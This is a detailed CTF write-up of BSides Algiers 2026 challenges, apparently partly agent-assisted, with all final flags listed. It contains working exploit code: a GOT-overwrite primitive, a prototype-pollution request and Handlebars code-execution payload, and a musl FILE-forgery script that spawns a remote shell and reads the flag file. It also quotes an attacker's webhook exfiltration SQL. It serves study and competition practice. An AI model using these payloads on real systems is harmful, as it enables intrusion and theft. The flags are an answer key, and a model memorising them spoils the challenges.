# BSides Algiers 2026 - my writeups (all solved challenges)

These are the challenges I finished, written up the way I actually worked: wrong assumptions
first, the thing that broke, the thing that fixed it, and the script that finally worked.
Most of the early ones use the `shellmates{...}` format; Muscleman (section 7) is a
`flag{...}` challenge and it's included here too, and every later solve goes in the same
place. Unfinished challenges - including Three Broken Schemes, which uses `RedX{...}` - stay
in the Near misses section at the end.

A fair warning up front: several of these were solved at 1am and the final scripts lived in
`/tmp`, which is now empty, so a couple of snippets are reconstructed from the session notes
rather than pasted from the original file. Where that's the case I say so.

---

## 1. CodeCracker (warmup)

**Files:** `CodeCracker.part-00`, `CodeCracker.part-01`, Drive zip `shellmates-warmup-codecracker`.

I joined the two parts first (`cat CodeCracker.part-00 CodeCracker.part-01 > CodeCracker.AppImage`)
and got a password-protected zip. My first mistake was `unzip -P 'shellmates-warmup-codecracker'`,
which refused with:

```
skipping: CodeCracker-1.0.0-x86_64.AppImage  need PK compat. v5.1 (can do v4.6)
```

I assumed it was a corrupted download for a minute, then just tried `7z x -p'...'` - it
extracted fine. The archive held a single Electron AppImage.

I expected to have to launch the GUI (I even checked for Xvfb and DISPLAY), but that felt
wrong for a warmup, so I ran `./CodeCracker.AppImage --appimage-extract` and went after the
`app.asar` instead. No `asar` tool installed, so I parsed the header by hand: at offset 12 of
the file is the header size, and the JSON starts at 16. Dumped every entry with a small
Python script, then read `src/renderer.js`:

- `sealedFlag` is 38 bytes.
- `decodeFlag(code)` XORs byte `i` with `code[i % code.length]`.
- the check is only `startsWith("she")`.

First I tried `strings` on the AppImage - nothing useful. Then I tried what everyone tries
by hand (000, 111, 123) - all fail the three-character check, which is the point of a
three-character check. Brute force over 000-999 took milliseconds:

```python
sealed = [
  0x47, 0x5a, 0x55, 0x58, 0x5e, 0x5d, 0x55, 0x46,
  0x55, 0x47, 0x49, 0x47, 0x07, 0x5e, 0x53, 0x04,
  0x5f, 0x03, 0x6b, 0x46, 0x00, 0x6b, 0x46, 0x58,
  0x07, 0x6d, 0x53, 0x46, 0x01, 0x47, 0x6b, 0x40,
  0x00, 0x04, 0x59, 0x01, 0x07, 0x4f
]
for code in [f"{i:03d}" for i in range(1000)]:
    dec = bytes(b ^ ord(code[i % len(code)]) for i, b in enumerate(sealed))
    if dec.startswith(b'she'):
        print(code, dec)
```

Output: `420 b'shellmates{w3lc0m3_t0_th3_cr3w_r00k13}'`

**Flag:** `shellmates{w3lc0m3_t0_th3_cr3w_r00k13}`

**What I'd tell someone else:** the AppImage was a red herring. The whole challenge was the
asar, and the "security" was a three-byte prefix check.

---

## 2. "0 0" - file-primitive pwn

**Service:** `pwn-readwritewhat.challenges.bsides.shellmates.club:11411`
**Dist:** `dist(2).zip` -> `main.c`, `chall`.

`main.c` gives you a path-based view/edit primitive. Viewing is gated by
`strstr(path, "flag")`, so the obvious move - read `flag.txt` - is blocked. My first script
did exactly that anyway, then I spent a while on path tricks:

- `./flag.txt`
- `/proc/self/root/flag.txt`
- symlink-ish paths

All blocked, and they always will be: it's a literal substring test on the path, and `flag.txt`
contains "flag" no matter how you spell the directory in front.

So I attacked the check instead. The binary mmaps a region and the edit primitive writes
through `/proc/self/mem`, which means I can write to its own GOT. The plan that worked:

1. Read `/proc/self/maps` to get the PIE base and libc base.
2. Resolve `getenv` in libc without knowing the libc version: walk the dynsym/GNU hash
   tables through `/proc/self/mem`.
3. Overwrite `strstr@GOT` with `getenv`.
4. Ask to view `flag.txt` - now the check is `getenv("flag.txt")`, which returns NULL, the
   guard "passes", and the file is printed.

The script is gone with `/tmp`, but the core of it was:

```python
maps = view("/proc/self/maps")
pie  = base_of(maps, "chall")
libc = base_of(maps, "libc.so")
getenv = resolve_symbol(libc, "getenv")      # via dynsym + GNU hash
strstr_got = pie + GOT_STRSTR                # from objdump -R
edit(strstr_got, p64(getenv))
print(view("flag.txt"))
```

Two false starts here: the first version overwrote the wrong GOT slot and just SIGSEGV'd the
process (the connection died with no output), and the second resolved the wrong libc base
because I matched the first mapping instead of the executable one. Checking `objdump -R chall`
for the real relocation offsets and printing the resolved addresses before using them fixed
both.

**Flag:** `shellmates{pr0c_s3lf_m3m_d03snt_c4r3_4b0ut_p3rm1ss10ns}`

**Lesson:** if a program checks a string with a library call, that call is part of your attack
surface. And `/proc/self/mem` really does not care about the permissions you'd expect.

---

## 3. TiDB grant-drift

**Files:** `tidb-ayayay.zip` - a 291 MB PCAP, `tidb.log`, nginx logs, provisioning audit,
credcheck log, dumpling log, grant-drift report, inventory.

Four findings were required: customer ID, connection ID of the first excess privilege, the
altered site, and an upstream issue number.

I started with the small files. `grant-drift-20261216T1834Z.json` named the rogue principal
`wc_cache_sync@%` with global privileges and a password change at 18:06:02. The service
account register didn't have it, which matched "nobody provisioned this".

**Wrong turn #1 - the connection ID.** 18:06:02 is where `wc_cache_sync` was *created*, so I
first reported the connection that did it (`2100668`). Then I actually read the log around
the failures and found earlier activity at 18:01:53 on `conn=2099970`:

```
CREATE USER IF NOT EXISTS 'su_2598'@'%'    -> denied (no CREATE User)
GRANT USAGE ON *.* TO 'su_2598'@'%'         -> denied (no Grant Option)
COM_CHANGE_USER  (to 'nx_cba67bd13590e29e') -> Access denied
CREATE USER IF NOT EXISTS 'su_2598'@'%'    -> CRUCIAL OPERATION, succeeded
GRANT USAGE ON *.* TO 'su_2598'@'%'         -> CRUCIAL OPERATION, succeeded
```

The PCAP confirmed it in stream 1205 (frames 134730-134739): two `0xff` error packets, a
command-17 (`COM_CHANGE_USER`) packet, another error, then `0x00` OK packets for the same
statements. So the first *exercise* of excess privilege is `2099970`, not the later, louder
one.

**Wrong turn #2 - the site.** I assumed the altered site was the attacker's second site
`st-f131e9` (`corvanestudioportfolio.test`, 10.84.17.90), because that's where all the
webhook traffic came from. But the actual *write* through the rogue principal was stream
2507, frame 293417:

```sql
INSERT INTO sdb_2456.wp_wc_webhooks (status, name, user_id, delivery_url, secret, ...)
VALUES ('active','Order sync',1,'https://hooks.paynotify-relay.test/v2/n/4427abc384cf65985a9d',
        'HsKp4UzouA8p4KHY7JDSAPUlv6XyPW62','order.created',...)
DELETE FROM sdb_2456.wp_options WHERE option_name='_transient_woocommerce_webhook_ids_status_active'
```

`sdb_2456` is `st-ac73d0` in the inventory. That's the store whose configuration was changed -
the webhook exfiltration channel, not the attacker's own portfolio site.

**Wrong turn #3 - the issue number.** I tried to search the web and the search tool answered
HTTP 402 (out of credits). I fell back to the GitHub API for `COM_CHANGE_USER` issues, which
gave me noisy results, and then fetched the TiDB 8.5.8 release notes directly. The PCAP
server greeting is `8.0.11-TiDB-v8.5.7`, and the 8.5.8 notes list:

> Fix the issue that COM_CHANGE_USER authentication failure might leave the connection in
> an inconsistent session state #69691

No CVE, which matches the "defect has no CVE" wording in the handoff.

Useful commands, roughly in the order I ran them:

```bash
tshark -r sitedb-sql-1-span.pcapng -q -z conv,tcp          # who talked to whom
tshark -r ... -Y 'mysql.user contains "wc_cache_sync"' -T fields \
  -e frame.number -e ip.src -e tcp.stream -e mysql.user   # find the rogue logins
tshark -r ... -Y 'tcp.stream==1205' -T fields \
  -e frame.number -e mysql.command -e mysql.query -e mysql.error.message
gdb -q -batch -ex 'core-file thumbnail-worker.core' ...    # (other challenge, same evening)
```

**Flag:** `shellmates{C-739904_2099970_st-ac73d0_69691}`

**Lesson:** "first" and "most visible" are not the same event, and the site that generates
traffic is not always the site that was modified.

---

## 4. Cursor Parallax (whitebox web)

**Source:** `dist(9).zip` - a FastAPI-ish studio plus a separate player origin.

The review page is the interesting one. It has a strict CSP:

```
script-src 'none'; connect-src 'none'; ... frame-src <player>
```

and it frames the player cross-origin. The player's JS records trusted pointer events and
beacons them to `/telemetry`; those coordinates land in `engagement_events` and the video's
owner can download them as CSV from `/api/studio/videos/{id}/events.csv`. The review page also
loads the creator's theme CSS from `/assets/theme/{video_id}.css`. So: creator-controlled CSS
+ reviewer's trusted mouse + owner-readable telemetry.

**Trial 1 - do fonts even load?** I assumed `default-src 'none'` would block fonts (there's no
`font-src`). Uploaded a TTF via the project-asset form anyway... and it loaded. Good: CSS can
pull my font from the same origin.

**Trial 2 - make the iframe move.** I set the audit-mark font-size to 80px, submitted, and
checked the CSV. The player logged `load` but no `move` - the iframe had been pushed clean off
where the bot's mouse path runs. Too much. A single glyph width of +400 units moved the
recorded x by a few pixels, which is the right size of signal.

**Trial 3 - counting characters.** For each character I made a font where that glyph is 1000
units wide and everything else 600, then measured how far the bot's cursor reading moved
compared to a baseline. First run was nonsense (~76 body characters) because I'd hit the
32-assets-per-video limit near the end: `u v w x y z _` were never uploaded and I'd recorded
them as "count 0". Second run, fresh account, two videos, correct baseline:

```
0:2 3:2 4:1 _:4 c:1 h:2 k:1 n:1 r:2 s:2 t:2 u:1 w:2 y:1
```

**Trial 4 - ordering.** I tried to solve the whole string as linear equations from multi-pair
ligature widths with a DFS. No solution under any tolerance I tried. That failure was the
useful part: single-pair calibration showed the `{s` ligature count was 0 but `{t` was 1 - the
body starts with `t`, not `s`. So I switched to measuring one adjacent pair group at a time
(`t->h x2`, `h->3 x2`, `3->_ x2`, `_->{c,k,t,w}`, `c->u`, `u->r`, `k->n`, `n->0`, `0->{r,w}`,
`w->{4,s}`, `4->y`, `y->end`) and solved the resulting multigraph as an Eulerian path from `t`
to `y`.

The measuring script, roughly (the full version dealt with a per-account review quota of 80,
which I hit mid-run and finished on another account):

```python
pairs=[tuple(x) for x in json.load(open(sys.argv[1]))]
s=requests.Session(); s.post(APP+'/login',data={...})
r=s.post(APP+'/studio/videos',data={'title':'Batch','url':'https://youtu.be/ABCDEFGHIJK',...})
vid=r.headers['location'].rsplit('/',1)[-1]
for i,(a,b) in enumerate(pairs): make_lig_font(a,b,f'/tmp/bp4/p{i}.ttf')
for i in range(len(pairs)):
    s.post(f'{APP}/studio/videos/{vid}/assets',files={'files':(f'p{i}.ttf',open(f'/tmp/bp4/p{i}.ttf','rb'),'font/ttf')})
s.post(f'{APP}/studio/videos/{vid}/assets',files={'files':('base.ttf',open(BASE,'rb'),'font/ttf')})
def meas(n):
    set_theme(s,vid,f"@font-face{{font-family:F;src:url('/assets/{vid}/{n}.ttf') format('truetype');unicode-range:U+0000-10FFFF;}}.audit-mark{{font-family:F,monospace!important;font-feature-settings:'liga' 1;}}")
    s.post(f'{APP}/studio/videos/{vid}/submit')
    wait_for_done(s,vid)
    return first_move_x(s,vid)
base=meas('base')
for i,(a,b) in enumerate(pairs):
    print(a+b, round((base-meas(f'p{i}'))/15))
```

**Flag:** `shellmates{th3_curs0r_kn0ws_th3_w4y}`

**Lesson:** "scripting removed" doesn't mean "no output channel". Pointer coordinates, focus,
scroll - anything the browser still produces - can be modulated by CSS alone.

---

## 5. Four Of A Kind

**Service:** `nc crypto-four-of-a-kind.challenges.bsides.shellmates.club 11103`

The server prints an 8-byte salt and asks for four byte-strings. It hashes
`H(x) = first 8 bytes of SHA256(salt || x)` as a big integer, and wants four *distinct* hashes
that XOR to zero. That's a 4-XOR / generalized birthday problem.

I used Wagner's algorithm: generate 2^23 counters, bucket by the top 22 bits of H, keep one
per bucket; generate another 2^23 and pair each with its bucket-mate, keeping pairs whose XOR
has those 22 bits zero. Do the same for a second range. Now every candidate from either side
has 22 zero top bits, so I only need a full 64-bit match between the two sorted lists - one
sort plus a binary search.

**Trial 1 - Python/numpy.** Correct but ~140 seconds. The server has `signal.alarm(120)`.
Useless by the time I'd have finished.

**Trial 2 - C++.** Rewrote it with OpenSSL SHA256. 42 seconds. Good enough. The core:

```cpp
static uint8_t salt[8];
static inline uint64_t H(uint64_t ctr){
    uint8_t msg[16];
    memcpy(msg,salt,8);
    for(int i=7;i>=0;i--){ msg[8+i]=ctr&0xff; ctr>>=8; }
    uint8_t dig[32]; SHA256(msg,16,dig);
    uint64_t h=0;
    for(int i=0;i<8;i++) h=(h<<8)|dig[i];
    return h;
}
// per side: bucket by h>>(64-22), pair second half against buckets,
// keep pairs with (h1^h2)>>(64-22)==0, then sort one side and binary-search the other
```

**Trial 3 - the offset bug.** The first C++ version found "a solution" whose four hashes XORed
to `0x94699f28ac03cd6d`. I had stored indices into each half of the range but forgot to add
the range offsets when printing the cards. I only caught it because I recomputed the XOR
locally before submitting - always do that with a randomized challenge. Fixed with `N` and
`3N` offsets.

**Trial 4 - "no hand".** Submitted and got `no hand`. Of course: the salt is regenerated per
connection, and I'd solved against an older connection's salt. The solve has to happen inside
the same socket session.

Final submitter:

```python
s=socket.create_connection(('crypto-four-of-a-kind.challenges.bsides.shellmates.club',11103),timeout=130)
s.settimeout(130)
buf=b''
while b'card 0 >' not in buf: buf+=s.recv(4096)
salt=re.search(rb'salt = ([0-9a-f]+)',buf).group(1).decode()
cards=subprocess.check_output(['/tmp/opencode/four',salt],text=True).split()
for c in cards: s.sendall((c+'\n').encode())
print(s.recv(4096).decode(errors='replace'))
```

**Flag:** `shellmates{th3_4byss_g4z3s_b4ck}`

---

## 6. Elden Lord: The Protectors of the Erdtree

**Files:** `dist(17).zip` (`server.js`) - and the live sanctuary.

This one is a two-halves flag: Morgott at the threshold keeps the first half, Radagon on the
throne the second. The description - "Poison the one, and the other will speak a rite that was
never his" - is the whole plan: prototype-pollute through Morgott, then abuse Handlebars
through the polluted prototype at Radagon.

**Trial 1 - where is the app?** The connection URL I was given serves the old Elden Lord world
app, and `/morgott` there returns `Cannot GET /morgott`. I then started guessing hostnames
(`web-protectors`, `web-erdtree`, ...) and paths, which was pointless and I was right to be
told to stop. The actual layout: instances are minted per player at `/omen-gate-<ward>/`, and
`POST /omen-gate/raise` provisions one:

```json
{"speaker":"The Omen Gate","message":"The gate groans open...","path":"/omen-gate-3823748243b2a9b11bb6ce27/","ready":false,"expiresIn":1800}
```

That path is exactly the `dist(17)` app, so I could rebuild it locally (`npm install`, then
`MORGOTT_FLAG=... RADAGON_FLAG=... node server.js`) and break it offline first.

**Morgott - prototype pollution.** `deepMerge(throneConfig, tribute)` walks into `__proto__`,
and `/sanctum` checks `gate.clearance >= 5` on a fresh `{}`:

```json
POST /morgott/configure
{"__proto__":{"clearance":5,"allowedProtoMethods":{"constructor":true,"apply":true,"split":true,"push":true,"pop":true}}}
GET /morgott/sanctum   -> firstHalf: "y0u_4r3_th3"
```

The configure request itself answers **500** with `RangeError: Maximum call stack size
exceeded` - the polluted prototype makes the recursive `for...in` loop forever - but the
pollution is already in place when it crashes, so the 500 is cosmetic.

**Radagon - the Handlebars escape.** Here I had the most fun and the most dead ends:

- The classic published Handlebars RCE payload died with `context.call is not a function`.
- `{{#with X}}` where X is a function calls it as `X.call(this)`. I hoped `this` was the code
  string, but `call` passes its argument as `thisArg`, not as a parameter, so
  `Function.call("code")` just makes an empty function.
- Calling the constructor as a helper (`{{fn "code"}}`) appends the helper `options` object
  as an extra argument, and `Function("code", options)` chokes on `[object Object]` as a
  parameter name.
- Nested subexpressions as callees aren't allowed: `((lookup ...) ...)` is a parse error.
- `{{this.push X}}` appends both X *and* the options object, so I had to pop once.

What worked in the end:

1. `(lookup (lookup "x" "constructor") "constructor")` reaches `Function` (allowed because we
   polluted `allowedProtoMethods`).
2. `#each` over an array holding `Function` makes `Function` the context *without calling it*,
   so `fn.apply` has `Function` as its receiver.
3. `(fn.apply 0 code)` runs `Function("return process.env.RADAGON_FLAG")`, and `{{this}}`
   executes the result.

```handlebars
{{#with "return process.env.RADAGON_FLAG"}}{{#with split as |code|}}{{#with "e"}}{{#with split as |arr|}}{{this.pop}}{{this.push (lookup (lookup "x" "constructor") "constructor")}}{{this.pop}}{{#each arr as |fn|}}{{#with (fn.apply 0 code)}}{{this}}{{/with}}{{/each}}{{/with}}{{/with}}{{/with}}{{/with}}
```

The response was `e2[object Object]&lt;&lt;&lt;3ld3n_l0rd_54c21bdf2075&gt;&gt;&gt;` - the junk is
intermediate renders, and I re-ran with `<<< >>>` markers around the env var to make sure the
value wasn't truncated.

**Joined:** `y0u_4r3_th3` + `_` + `3ld3n_l0rd_54c21bdf2075`

**Flag:** `shellmates{y0u_4r3_th3_3ld3n_l0rd_54c21bdf2075}`

**Lesson:** if one endpoint lets you pollute `Object.prototype`, audit every library in the
same process for options read off the prototype. Handlebars' own "prototype access control"
was exactly what the pollution switched off.

---

## 7. Muscleman (pwn)

**Files:** `/pwn/chall`, `/pwn/libc.so`; remote `136.71.32.116:6028`.

This one looked like a classic ret2libc at first, which was the first wrong turn. `chall`
leaks an address with `printf("%p", puts_got)` (no newline, so the initial read has to wait
for the bytes rather than a line), reads at most 254 bytes with `fgets(buf, 0xff, stdin)`
into a 0x1010 stack buffer, and copies 0x100 of it with `memcpy(stderr, buf, 0x100)`.
There is no stack overflow there - the read is too small and the copy lands in static
storage - so ret2libc was a dead end.

The provided libc is musl 1.2.2 (the binary's interpreter is `./libc.so`). The
`memcpy(stderr, buf, 0x100)` overwrites musl's static `__stderr_FILE` at `libc + 0xa60e0`
for the first 0x100 bytes (byte 254 is the NUL `fgets` appends, byte 255 is uninitialized
but only hits padding before `__stdin_FILE` at `0xa61e0`). The useful FILE offsets in musl:

| offset | field |
|---|---|
| `0x00` | flags |
| `0x08` | rpos |
| `0x10` | rend |
| `0x18` | close |
| `0x20` | wend |
| `0x28` | wpos |
| `0x38` | wbase |
| `0x48` | write |
| `0x50` | seek |
| `0x78` | fd |
| `0x8c` | lock |

On exit, `__stdio_exit` calls `close_file(stderr)` (`__stdio_exit` at `0x53a01`,
`close_file` at `0x539b1`). The path through it: if `lock < 0` it skips `__lockfile`; if
`wpos != wbase` it calls `[f+0x48]` with `rdi=f, rsi=0, rdx=0`; if `rpos != rend` it tail-jumps
to `seek`. In this musl build there is no `close` call at the end.

So the whole exploit is one forged `FILE` at the top of the buffer:

- `b"sh\0"` at offset 0 (so `f` itself points at the command string)
- `wpos = 1`, `wbase = 0` (non-empty write buffer)
- `write = system`
- `lock = -1` (skip locking)

`system` comes from the leak: `system = leak - 0x570cd + 0x4955a` (`puts=0x570cd`,
`system=0x4955a` in the supplied musl). Then `close_file(stderr)` becomes `system("sh")`.

Final remote script (`/tmp/opencode/muscleman/solve.py`):

```python
import socket, struct, re, time, sys

HOST, PORT = '136.71.32.116', 6028
s = socket.create_connection((HOST, PORT), timeout=15)
s.settimeout(5)
buf = b''
while b'0x' not in buf or b'\n' not in buf.split(b'0x', 1)[1]:
    try:
        chunk = s.recv(4096)
    except socket.timeout:
        break
    if not chunk:
        break
    buf += chunk
leak = int(re.search(rb'0x[0-9a-fA-F]+', buf).group(0), 16)
system = leak - 0x570cd + 0x4955a

payload = bytearray(254)
payload[0:3] = b'sh\x00'
struct.pack_into('<Q', payload, 0x28, 1)        # wpos
struct.pack_into('<Q', payload, 0x38, 0)        # wbase
struct.pack_into('<Q', payload, 0x48, system)   # write -> system
struct.pack_into('<i', payload, 0x8c, -1)       # lock
s.sendall(bytes(payload))
time.sleep(0.5)
s.sendall(b'id; ls -la /pwn; cat /pwn/flag.txt\n')
# ... read until quiet timeout ...
```

I verified it locally first, then on the remote. One wrinkle: the remote `check.py` used
`xxd` to hex-verify `/pwn/flag.txt`, but `xxd` is not installed there; I fell back to
`wc -c` + `cat`, and a 41-byte file containing:

```
flag{evenintheeraofdoomfsopisjustsoso..}
```

The `..` at the end is part of the flag, not a truncation - `wc -c` confirmed 41 bytes
(`flag{` + 35 + `}` = 41). The only other flag-like path on the box was
`/proc/kpageflags`, a decoy.

**Flag:** `flag{evenintheeraofdoomfsopisjustsoso..}`

**Lesson:** when the obvious overflow isn't there, look at what the copy *does* hit. musl's
static FILE structs are a single global overwrite away from `system()`, and you don't even
need a valid `close` pointer - `write` is enough.

---

## Near misses (not counted as solved)

These got real time but no accepted flag. Kept separate on purpose.

### Elden Lord: The Forge
Recovered the three server-side fragments (`dr4g0n_sl4y3r`, `b0rn_ch0s3n`, `f3ll_0m3n`) and
submitted `shellmates{dr4g0n_sl4y3r_b0rn_ch0s3n_f3ll_0m3n}` - rejected. A fresh account
confirmed the fragments are what the server records, and `/api/rune/submit` rejected every
ordering and casing variant I tried. The Patches oath is an obvious honeypot (Berserk answers),
but its accepted answers still produce `b0rn_ch0s3n`, so I never found the substitution the
hint was pointing at.

### Old and Not Reliable
I did trace the crash properly: `incident.arim` overflows the stack in the `CMT` chunk of the
legacy `libarray` parser, a ROP chain mmaps RWX at `0x13370000`, and the `PIX` chunk holds an
AES-NI stub that decrypts a UPX-packed ELF and memfd-execs it. Running that payload with
password `unp4ck_th3_c0r3` produced `/tmp/.arv_*.jpg` whose OCR resembles
`SHELLMATES{M3MFD_3X3C_TH3_LAST_FAULT_N3V3R_RAN}`. Every leet variant I tried was rejected,
so the exact characters are still wrong.

### Patchwork
Recovered the ten 32x32 patches from the client gradients (iDLG labels + DLG inversion, all
residuals ~1e-6) and read the sentence `gr4d13nts_n3v3r_f0rg3t` - font-matched against
DejaVu Sans Mono Bold and confirmed by multi-seed convergence. Both `gr4di3nts...` and
`gr4d13nts...` were rejected, so either the exact leet differs or the sentence is the honeypot.

### Three Broken Schemes
Answered Q1-Q9 (key reuse, XOR/ECB reasoning, and friends). Part 3 is a 112-byte base64
AES-ECB token with no key or oracle supplied, so Q10's `RedX{...}` flag was never recovered.

### shellbox
In progress. The `seek-preview` endpoint skips the premium check (15 s windows can tile a
premium video), but exhaustive OCR/audio analysis of the premium previews found no flag, and
the premium `/stream` is a hard 403. Suspect the flag only exists in the original stream
(subtitle/metadata track), which I haven't managed to reach.

---

## Flags

| Challenge | Flag |
|---|---|
| CodeCracker | `shellmates{w3lc0m3_t0_th3_cr3w_r00k13}` |
| 0 0 | `shellmates{pr0c_s3lf_m3m_d03snt_c4r3_4b0ut_p3rm1ss10ns}` |
| TiDB grant-drift | `shellmates{C-739904_2099970_st-ac73d0_69691}` |
| Cursor Parallax | `shellmates{th3_curs0r_kn0ws_th3_w4y}` |
| Four Of A Kind | `shellmates{th3_4byss_g4z3s_b4ck}` |
| Elden Lord: The Protectors of the Erdtree | `shellmates{y0u_4r3_th3_3ld3n_l0rd_54c21bdf2075}` |
| Muscleman | `flag{evenintheeraofdoomfsopisjustsoso..}` |
